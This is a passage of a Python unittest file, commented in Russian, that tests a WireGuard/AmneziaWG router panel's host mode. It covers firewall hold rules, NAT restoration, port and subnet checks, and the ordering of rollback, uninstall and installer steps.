        self.e.build_ruleset(self.t, tw.st())
        names, kw = self.kw()
        self.assertEqual(names, ["awg0"])
        self.assertEqual(kw["closed_ifaces"], [W])
        self.assertIsInstance(kw["c2c"], bool)

    def test_router_hold_file_single(self):
        t = tw.router()
        self.e.link_info = mock.Mock(return_value=None)
        self.e.build_ruleset(t, tw.st(), iface=routernet.LINK_TOKEN)
        names, kw = self.kw()
        self.assertEqual((names, kw["closed_ifaces"]), ([routernet.LINK_TOKEN], ()))


class HoldFilesHostTest(unittest.TestCase):
    """Правила «до панели» на хосте: служба WireGuard ставит их из своей папки — те же правила (с обоими интерфейсами),
    IPv6 — одной таблицей у обеих служб; «Вернуть всё напрямую» — ей файл-разрешение (без панели всё напрямую)."""

    def setUp(self):
        self.h = HostRoot(self)
        p = mock.patch.object(config, "DRY_RUN", False)
        p.start()
        self.addCleanup(p.stop)
        self.e = tr.eng()
        self.e.hold_ruleset = mock.Mock(return_value="table ip awgr\n")
        self.t = host_target()
        self.t.wg_net = tw.WG_NET
        self.t.host_path = lambda p: self.h.root + p
        os.makedirs(self.h.root + config.HOST_AWG_DIR)

    def test_both_services(self):
        self.e._save_hold(self.t, tw.st())
        hold, hold6 = wginput.hold_paths(HD)
        self.assertEqual(self.h.read(hold), "table ip awgr\n")
        self.assertEqual(self.h.read(f"{config.HOST_AWG_DIR}/awgr-hold-awg0.nft"), "table ip awgr\n")
        self.assertEqual(self.h.read(hold6), es.v6_ruleset(TWO))
        self.assertEqual(self.h.read(f"{config.HOST_AWG_DIR}/awgr-hold6-awg0.nft"), es.v6_ruleset(TWO))

    def test_restore_lets_it_go_direct(self):
        hold, hold6 = wginput.hold_paths(HD)
        with open(self.h.root + hold6, "w") as f:
            f.write("x")
        self.e._save_hold(self.t, tw.st(on_stop="restore"))
        self.assertEqual(self.h.read(hold), wginput.HOLD_RESTORE)
        self.assertFalse(self.h.exists(hold6))
        self.assertFalse(self.h.exists(f"{config.HOST_AWG_DIR}/awgr-hold-awg0.nft"))

    @unittest.skipUnless(os.geteuid() == 0 and shutil.which("nft") and shutil.which("unshare"), "nft as root")
    def test_restore_file_applies(self):
        with tempfile.NamedTemporaryFile("w", suffix=".nft", delete=False) as f:
            f.write(wginput.HOLD_RESTORE)
        self.addCleanup(os.unlink, f.name)
        self.assertEqual(subprocess.run(["unshare", "-rn", "nft", "-f", f.name]).returncode, 0)

    def test_without_the_server_nothing(self):
        os.unlink(self.h.root + f"{HD}/{W}.conf")
        self.e._save_hold(self.t, tw.st())
        self.assertFalse(self.h.exists(wginput.hold_paths(HD)[0]))


class HostSidesTest(unittest.TestCase):
    """Всё остальное, что знало один интерфейс клиентов: IPv6, запасная таблица, входящие к DNS и посреднику, проверка
    обратного пути, подсети для DNS и посредника, учёт, NAT после сброса правил."""

    def setUp(self):
        p = mock.patch.object(config, "DRY_RUN", False)
        p.start()
        self.addCleanup(p.stop)
        self.e = tr.eng()
        self.t = host_target()
        self.t.wg_net = tw.WG_NET
        self.cmds = []
        self.t.ns = lambda cmd, **kw: self.cmds.append(cmd) or cp(rc=1)
        self.t.native = lambda cmd, **kw: self.cmds.append(cmd) or cp()

    def test_v6_both_even_when_off(self):
        written = {}
        with mock.patch("builtins.open", mock.mock_open()) as m:
            self.e._sync_v6(self.t)
            written["on"] = "".join(c.args[0] for c in m().write.call_args_list)
        self.t.wg_net = None
        self.e._v6_key = None
        with mock.patch("builtins.open", mock.mock_open()) as m:
            self.e._sync_v6(self.t)
            written["off"] = "".join(c.args[0] for c in m().write.call_args_list)
        self.assertEqual(written["on"], es.v6_ruleset(TWO))
        self.assertEqual(written["off"], es.v6_ruleset(TWO))

    def test_closed_fallback_both(self):
        with mock.patch("builtins.open", mock.mock_open()) as m:
            self.e._close_forward(self.t)
        self.assertEqual("".join(c.args[0] for c in m().write.call_args_list), es.closed_ruleset(TWO))

    def test_input_rules_both(self):
        self.e._input_rule(self.t, "add", [("udp", 53)])
        sh = self.cmds[-1][2]
        self.assertIn("INPUT -i awg0 -p udp --dport 53", sh)
        self.assertIn("INPUT -i awgw0 -p udp --dport 53", sh)

    def test_input_rules_off_removed_too(self):
        self.t.wg_net = None
        self.e._input_rule(self.t, "del", [("udp", 53)])
        self.assertIn("iptables -D INPUT -i awgw0 -p udp --dport 53", self.cmds[-1][2])

    def test_input_rules_follow_the_interfaces(self):
        self.e.sni, self.e.dns = object(), object()
        self.e._input_ifs = ("awg0",)
        self.e._input_rules_follow(self.t)
        self.assertEqual(len(self.cmds), 2)
        self.assertIn("-i awgw0", self.cmds[0][2])
        self.e._input_rules_follow(self.t)
        self.assertEqual(len(self.cmds), 2)                             # тот же набор — ничего

    def test_rp_filter(self):
        self.e._sysctl(self.t)
        self.assertIn(["sysctl", "-qw", "net.ipv4.conf.awgw0.rp_filter=2"], self.cmds)

    def test_dns_and_handler_answer_wg_clients(self):
        self.assertEqual(self.e.client_subnets(self.t, ("10.8.1.1", "10.8.1.0/24")), ["10.8.1.0/24", tw.WG_NET])
        self.t.wg_net = None
        self.assertEqual(self.e.client_subnets(self.t, ("10.8.1.1", "10.8.1.0/24")), ["10.8.1.0/24"])

    def test_nat_back_after_a_flush(self):
        """Сброс всех правил на хосте стирает и NAT из PostUp службы WireGuard: «Напрямую» у его клиентов — заново (Л1.05)."""
        w = system.WgHostTarget(HD)
        w.read_file = lambda p: tw.WG_CONF + "PostUp = " + awgserver.nat_hooks(tw.WG_NET)[0] + "\n"
        w.native = mock.Mock(return_value=cp("AWGR_BACK\n"))
        self.e._host_nat_back(w)
        script = w.native.call_args.args[0][2]
        self.assertIn("iptables -C FORWARD -i awgw0 -j ACCEPT", script)
        self.assertIn(f"-s {tw.WG_NET}", script)
        self.assertEqual(self.e.event.call_args.args[1].key, "ev.host_nat_back")

    def test_nat_back_in_the_pass(self):
        import inspect
        from app import engine
        src = inspect.getsource(engine.Engine.reconcile)
        self.assertIn("self._host_nat_back(w)", src)
        self.assertIn('w = getattr(t, "wg", None)', src)


class HostApiTest(unittest.TestCase):
    """API: в режиме хоста сервер WireGuard есть; смена порта — перезапуск его службы, порт — в ufw; не поднялся — прежний
    конфиг и перезапуск, ошибка у поля."""

    def setUp(self):
        self.h = HostRoot(self)
        self.e = mock.Mock()
        self.t = host_target()
        self.t.read_file = lambda p: tr.CONF
        self.t.wg_net = tw.WG_NET
        self.w = system.WgHostTarget(HD)
        self.w.restart = mock.Mock()
        self.t.wg = self.w
        self.e.target = self.t
        self.e.lock = contextlib.nullcontext()
        self.e.wg_on.return_value = True
        self.e.store.snapshot.return_value = tw.st()
        self.sm = users.ServerManager(self.e)

    def test_view(self):
        v = self.sm.wg_view()
        self.assertTrue(v["available"])
        self.assertEqual((v["port"], v["address"], v["running"]), (4242, tw.WG_NET, True))

    def test_port(self):
        self.w.stays_up = mock.Mock(return_value=True)
        out = self.sm.update_wg({"port": 4343})
        self.assertTrue(out["configs"])
        self.w.restart.assert_called_once()
        self.assertIn(("ufw", 4343), self.h.log)
        self.assertEqual(awgserver.parse(self.h.read(f"{HD}/{W}.conf")).port, 4343)

    def test_port_failed_back(self):
        self.w.stays_up = mock.Mock(return_value=False)
        with self.assertRaises(users.UserError) as c:
            self.sm.update_wg({"port": 4343})
        self.assertEqual(c.exception.msg.key, "srv.port_failed")
        self.assertEqual(awgserver.parse(self.h.read(f"{HD}/{W}.conf")).port, 4242)
        self.assertEqual(self.w.restart.call_count, 2)
        self.assertNotIn(("ufw", 4343), self.h.log)


class HostAwgChecksTest(unittest.TestCase):
    """Одна проверка на оба сервера и в режиме хоста: порт AmneziaWG не становится портом WireGuard (Р6), подсеть AmneziaWG не
    наезжает на подсеть WireGuard (С8) — и выключенного: его подсеть занята в его конфиге."""

    def setUp(self):
        self.h = HostRoot(self)
        self.e = mock.Mock()
        self.e.target = host_target()
        self.e.lock = contextlib.nullcontext()
        self.e.store.snapshot.return_value = {"settings": {}, "keys": {}}
        self.sm = users.ServerManager(self.e)

    def update(self, body):
        class Stop(Exception):
            pass
        with mock.patch.object(self.sm, "load", return_value=(awgserver.parse(tr.CONF), [])), \
                mock.patch.object(users.ServerManager, "subnet_follows_conf", return_value=True), \
                mock.patch.object(self.sm, "_write", side_effect=Stop):
            try:
                self.sm.update_server(body)
            except Stop:
                return None
            except users.UserError as e:
                return e.msg.key

    def test_port(self):
        self.assertEqual(self.update({"port": 4242}), "srv.port_busy")
        self.assertIsNone(self.update({"port": 4343}))

    def test_subnet_of_a_switched_off_server(self):
        self.assertIsNone(self.e.target.wg_net)                        # выключен: в правилах его нет
        self.assertEqual(self.update({"address": "10.8.2.0/23"}), "srv.subnet_wg")
        self.assertIsNone(self.update({"address": "10.8.4.0/24"}))


# =============================================================================================== откат, удаление, установщик
class LeaveHostTest(unittest.TestCase):
    """Откат ниже 1.27.0 в режиме хоста: служба WireGuard уходит первой (прежняя версия её не знает — её клиенты шли бы NAT из
    PostUp мимо выходов, С17); не ушла — отката нет."""

    def setUp(self):
        h = signal.getsignal(signal.SIGHUP)
        self.addCleanup(signal.signal, signal.SIGHUP, h)

    def run_main(self, fail=False, router=False):
        from app import leave
        order = []

        def rm():
            order.append("wg-host")
            if fail:
                raise system.SysError("boom")
            return ["the WireGuard server on the host (awg-router-wg) is removed"]
        out = io.StringIO()
        with mock.patch.object(wginput, "host_present", return_value=True), \
                mock.patch.object(wginput, "remove_host", side_effect=rm), \
                mock.patch.object(routernet, "present", side_effect=lambda: order.append("present") or router), \
                mock.patch.object(wginput, "remove", side_effect=lambda: order.append("wg") or []), \
                contextlib.redirect_stdout(out):
            rc = leave.main([])
        return rc, order, out.getvalue()

    def test_removed(self):
        rc, order, out = self.run_main()
        self.assertEqual(rc, 0)
        self.assertEqual(order, ["wg-host", "present"])
        self.assertIn("is removed", out)

    def test_failure_no_rollback(self):
        rc, order, out = self.run_main(fail=True)
        self.assertEqual(rc, 1)
        self.assertEqual(order, ["wg-host"])
        self.assertIn("Nothing was rolled back", out)


class UninstallHostTest(unittest.TestCase):
    """Удаление в режиме хоста: служба WireGuard — прочь раньше правил панели (без них её клиенты шли бы NAT из PostUp
    мимо выходов)."""

    def test_before_teardown(self):
        from app import uninstall
        order = []
        eng = mock.Mock()
        eng.remove_own_addrs.return_value = []
        eng.teardown.side_effect = lambda: order.append("teardown")
        t = mock.Mock(exists=True, conf_path="/x", read_file=lambda p: "")
        t.name = "host"
        h = signal.getsignal(signal.SIGHUP)
        self.addCleanup(signal.signal, signal.SIGHUP, h)
        with mock.patch.object(config, "AWG_MODE", "host"), mock.patch.object(uninstall, "Engine", return_value=eng), \
                mock.patch.object(uninstall, "Store"), mock.patch.object(uninstall.webfront, "remove"), \
                mock.patch.object(wginput, "remove_host", side_effect=lambda: order.append("wg-host") or ["x"]), \
                mock.patch.object(system, "discover", return_value=t), contextlib.redirect_stdout(io.StringIO()):
            uninstall.main()
        self.assertEqual(order, ["wg-host", "teardown"])


@unittest.skipUnless(shutil.which("bash") and shutil.which("flock"), "needs bash and flock")
class ShellHostTest(unittest.TestCase):
    """Оболочка установщика: откат видит и одну службу WireGuard на хосте; router_down (удаление без образа панели) убирает
    её — ключи и клиенты на месте; убирая программы панели с хоста, — и wg, wg-quick."""

    def setUp(self):
        import test_v127_installer as ti
        self.ti = ti
        self.t = ti.InstallerShellTest("test_router_down")
        self.t.setUp()
        self.addCleanup(self.t.doCleanups)
        b = os.path.join(self.t.tmp, "bin")
        with open(os.path.join(b, "systemctl"), "w") as f:
            f.write('#!/bin/sh\necho "systemctl $*" >>"$DOCKER_LOG"\n')
        os.chmod(os.path.join(b, "systemctl"), 0o755)
        self.unit = os.path.join(self.t.tmp, "awg-router-wg.service")
        open(self.unit, "w").close()
        self.wgd = os.path.join(self.t.tmp, "awg-server", "wg")
        os.makedirs(self.wgd)
        for n in (f"{W}.conf", "clientsTable", f"awgr-hold-{W}.nft", f"awgr-hold6-{W}.nft"):
            open(os.path.join(self.wgd, n), "w").close()

    def test_rollback_with_only_the_host_service(self):
        fns = "".join(self.ti.sh_fn(self.t.sh, n) for n in ("ver_ge", "image_ref", "docker_arch", "pull_image", "old_images", "docker_up", "start_daemon", "link_mine", "has_1270",
                                                              "leave_router"))
        r, log = self.t.run_sh(fns + f'leave_router "{self.t.tmp}"\necho "rc=$?"\n', ROUTER_THERE="0", WG_THERE="0",
                               WG_UNIT_FILE=self.unit)
        self.assertIn("python3 -m app.leave", log)
        self.assertLess(log.index("docker stop -t 20 awg-router"), log.index("python3 -m app.leave"))
        self.assertIn("Removing the WireGuard server", r.stdout)
        os.unlink(self.unit)
        r, log = self.t.run_sh(fns + f'leave_router "{self.t.tmp}"\necho "rc=$?"\n', ROUTER_THERE="0", WG_THERE="0",
                               WG_UNIT_FILE=self.unit)
        self.assertNotIn("python3 -m app.leave", log)

    def test_router_down_removes_the_service(self):
        body = f'DIR="{self.t.tmp}"\n' + self.ti.sh_fn(self.t.sh, "socks_down") + self.ti.sh_fn(self.t.sh, "host_unit_off") + self.ti.sh_fn(self.t.sh, "wg_host_down") + self.ti.sh_fn(self.t.sh, "link_mine") + self.ti.sh_fn(self.t.sh, "router_down") + "router_down\n"
        r, log = self.t.run_sh(body, WG_UNIT_FILE=self.unit)
        self.assertIn("systemctl disable --now awg-router-wg", log)
        self.assertLess(log.index("systemctl disable --now awg-router-wg"), log.index("systemctl daemon-reload"))
        self.assertFalse(os.path.exists(self.unit))
        self.assertEqual(sorted(os.listdir(self.wgd)), ["awgw0.conf", "clientsTable"])   # ключ и клиенты — на месте

    def test_runtime_removal_takes_wg(self):
        fn = self.ti.sh_fn(self.t.sh, "remove_host_runtime")
        self.assertIn('rm -rf "$WG_BIN"', fn)                                  # своя папка программ WireGuard
        self.assertNotIn('"$HOST_BIN/wg"', fn)                                 # чужой wg в /usr/local/bin — не трогать


if __name__ == "__main__":
    unittest.main()
